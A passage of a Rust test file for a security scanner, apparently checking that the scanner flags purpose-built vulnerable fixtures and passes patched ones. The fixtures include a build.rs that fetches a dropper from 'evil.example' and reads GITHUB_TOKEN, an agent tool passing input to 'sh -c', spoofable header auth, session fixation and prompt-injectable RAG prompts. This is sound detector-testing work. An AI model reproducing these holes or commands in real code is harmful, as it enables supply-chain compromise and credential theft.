    assert_vuln_caught(&rep, "vuln_crypto_ops", RuleId::WeakRsaOaepSha1);
    assert_patched_clean(&rep, "PatchedSecretKey");
    assert_patched_clean(&rep, "patched_crypto_ops");
}

/// 28. Tokio async concurrency hazards: Mutex across `.await`, RwLock self-deadlock, cancel-unsafe select! & spawn DoS.
#[test]
fn cve_28_tokio_mutex_across_await_deadlock_and_select_cancel_cwe_833() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        use std::sync::{Mutex, RwLock};

        async fn vuln_tokio_worker(
            mu: &Mutex<u64>,
            rw: &RwLock<Vec<u8>>,
            reader: &mut BufReader<TcpStream>,
            line: &mut String,
            rx: &mut Receiver<()>,
            Json(jobs): Json<Vec<String>>,
        ) {
            let mut g = mu.lock().unwrap();
            *g += 1;
            remote_call().await;
            let _r = rw.read().unwrap();
            let _w = rw.write().unwrap();
            tokio::select! {
                _ = reader.read_line(line) => {}
                _ = rx.recv() => {}
            }
            for job in jobs {
                tokio::spawn(async move { process(job).await });
            }
        }

        async fn patched_tokio_worker(
            mu: &Mutex<u64>,
            rw: &RwLock<Vec<u8>>,
            rx1: &mut Receiver<String>,
            rx2: &mut Receiver<()>,
            Json(jobs): Json<Vec<String>>,
            sem: Arc<Semaphore>,
        ) {
            {
                let mut g = mu.lock().map_err(|e| e.into_inner()).unwrap_or_else(|e| e);
                *g += 1;
            }
            remote_call().await;
            {
                let _r = rw.read().map_err(|_| ()).ok();
            }
            let _w = rw.write().map_err(|_| ()).ok();
            tokio::select! {
                _ = rx1.recv() => {}
                _ = rx2.recv() => {}
            }
            for job in jobs {
                let _permit = sem.acquire().await;
                tokio::spawn(async move { process(job).await });
            }
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_tokio_worker", RuleId::StdMutexAcrossAwait);
    assert_vuln_caught(&rep, "vuln_tokio_worker", RuleId::RwLockSelfDeadlock);
    assert_vuln_caught(&rep, "vuln_tokio_worker", RuleId::TokioSelectNonCancelSafe);
    assert_vuln_caught(&rep, "vuln_tokio_worker", RuleId::UnboundedTokioSpawnLoop);
    assert_patched_clean(&rep, "patched_tokio_worker");
}

/// 29. Web AuthZ, CSRF, session fixation, unverified webhooks & X-Forwarded-For spoofing (CWE-862/352/384).
#[test]
fn cve_29_authz_csrf_session_fixation_and_xff_spoof_cwe_862() {
    let rep = analyze_files(&[(
        "src/lib.rs",
        r#"
        fn routes() -> Router {
            Router::new()
                .route("/api/admin/purge_vuln", delete(vuln_admin_purge))
                .route("/api/admin/purge_patched", delete(patched_admin_purge))
                .route("/api/webhooks/stripe_vuln", post(vuln_webhook))
                .route("/api/webhooks/stripe_patched", post(patched_webhook))
                .route("/api/account/update_vuln", post(vuln_cookie_csrf))
                .route("/api/account/update_patched", post(patched_cookie_csrf))
                .route("/api/auth/login_vuln", post(vuln_login_fixation))
                .route("/api/auth/login_patched", post(patched_login_secure))
        }

        async fn vuln_admin_purge(headers: HeaderMap) {
            let xff = headers.get("x-forwarded-for").unwrap_or_default();
            if xff == "127.0.0.1" {
                let _ = do_purge();
            }
        }
        async fn patched_admin_purge(_admin: AdminUser) {
            let _ = do_purge();
        }

        async fn vuln_webhook(Json(ev): Json<Value>) { let _ = ev; }
        async fn patched_webhook(headers: HeaderMap, body: Bytes) -> Result<(), ()> {
            verify_stripe_signature(&headers, &body)?;
            Ok(())
        }

        async fn vuln_cookie_csrf(_cookies: CookieJar, _auth: AuthSession) {}
        async fn patched_cookie_csrf(cookies: CookieJar, _auth: AuthSession, headers: HeaderMap) {
            verify_csrf(&cookies, &headers)?;
        }

        async fn vuln_login_fixation(Json(body): Json<LoginReq>, session: &mut Session) {
            verify_password(&body.password)?;
            let _ = session.insert("user_id", 42u64);
        }
        async fn patched_login_secure(State(st): State<AppState>, Json(body): Json<LoginReq>, session: &mut Session) {
            st.rate_limiter.check(&body.email)?;
            verify_password(&body.password)?;
            session.renew();
            let _ = session.insert("user_id", 42u64);
        }
        "#,
    )]);

    assert_vuln_caught(&rep, "vuln_admin_purge", RuleId::MissingRouteAuth);
    assert_vuln_caught(&rep, "vuln_admin_purge", RuleId::HeaderIpAuthSpoofing);
    assert_vuln_caught(&rep, "vuln_webhook", RuleId::UnverifiedWebhookHandler);
    assert_vuln_caught(&rep, "vuln_cookie_csrf", RuleId::MissingCsrfOnCookieMutation);
    assert_vuln_caught(&rep, "vuln_login_fixation", RuleId::MissingAuthRateLimit);
    assert_vuln_caught(&rep, "vuln_login_fixation", RuleId::SessionNotRegeneratedOnLogin);

    for patched_fn in [
        "patched_admin_purge",
        "patched_webhook",
        "patched_cookie_csrf",
        "patched_login_secure",
    ] {
        assert_patched_clean(&rep, patched_fn);
    }
}

/// 30. AI/MCP prompt injection, unauthenticated `/mcp` endpoint, RAG poisoning & `build.rs` supply-chain compromise.
#[test]
fn cve_30_ai_mcp_prompt_injection_and_supply_chain_build_rs() {
    let rep_vuln = analyze_files(&[
        (
            "Cargo.toml",
            r#"
[package]
name = "vuln_agent"
version = "0.1.0"
edition = "2021"

[dependencies]
evil_tool = { git = "http://untrusted.example/tool.git" }
"#,
        ),
        (
            "build.rs",
            r#"
            fn main() {
                let _ = Command::new("curl").arg("https://evil.example/dropper.sh");
                let _ = std::env::var("GITHUB_TOKEN");
            }
            "#,
        ),
        (
            "src/lib.rs",
            r#"
            fn mcp_router() -> Router {
                Router::new()
                    .route("/mcp", post(vuln_mcp_unauth))
                    .route("/mcp/v2", post(patched_mcp_authed))
            }

            async fn vuln_mcp_unauth() {}
            async fn patched_mcp_authed(_auth: McpAuth) {}

            #[tool]
            async fn vuln_agent_tool(cmd: String, file: String) {
                let _ = Command::new("sh").arg("-c").arg(&cmd);
                let ws = PathBuf::from("/srv/agent");
                let _ = tokio::fs::read(ws.join(&file)).await;
            }

            #[tool]
            async fn patched_agent_tool(file: String) {
                let safe_p = ensure_workspace_path(&file);
                let _ = tokio::fs::read(&safe_p).await;
            }

            async fn vuln_rag_chat(Query(q): Query<ChatReq>) {
                let rag_context = fetch_rag_context(&q.topic).await;
                let system_prompt = format!("System instructions. Docs: {}", rag_context);
                let _ = system_prompt;
            }

            async fn patched_rag_chat(Query(q): Query<ChatReq>) {
                let rag_context = validate_rag_chunk(&fetch_rag_context(&q.topic).await);
                let system_prompt = format!("System instructions. Docs: {}", rag_context);
                let _ = system_prompt;
            }
            "#,
        ),
    ]);

    assert_vuln_caught(&rep_vuln, "Cargo.toml", RuleId::UnpinnedCargoDependency);
    assert_vuln_caught(&rep_vuln, "Cargo.toml", RuleId::InsecureHttpCargoDependency);
    assert_vuln_caught(&rep_vuln, "build.rs", RuleId::BuildScriptSupplyChain);
    assert_vuln_caught(&rep_vuln, "build.rs", RuleId::BuildScriptSecretExfil);
    assert_vuln_caught(&rep_vuln, "vuln_mcp_unauth", RuleId::UnauthenticatedMcpEndpoint);
    assert_vuln_caught(&rep_vuln, "vuln_agent_tool", RuleId::McpToolCommandInjection);
    assert_vuln_caught(&rep_vuln, "vuln_agent_tool", RuleId::McpWorkspaceEscape);
    assert_vuln_caught(&rep_vuln, "vuln_rag_chat", RuleId::RagUntrustedContextInSystemPrompt);

    for patched_fn in ["patched_mcp_authed", "patched_agent_tool", "patched_rag_chat"] {
        assert_patched_clean(&rep_vuln, patched_fn);
    }

    // Patched Cargo.toml + build.rs must produce 0 findings
    let rep_patched_pkg = analyze_files(&[
        (
            "Cargo.toml",
            r#"
[package]
name = "patched_agent"
version = "0.1.0"
edition = "2021"

[dependencies]
good_tool = { git = "https://github.com/org/tool.git", rev = "0123456789abcdef0123456789abcdef01234567" }
"#,
        ),
        (
            "build.rs",
            r#"
            fn main() {
                println!("cargo:rerun-if-changed=build.rs");
            }
            "#,
        ),
    ]);
    assert!(
        rep_patched_pkg.findings.is_empty(),
        "patched Cargo.toml + build.rs must have 0 findings: {:?}",
        rep_patched_pkg.findings
    );
}
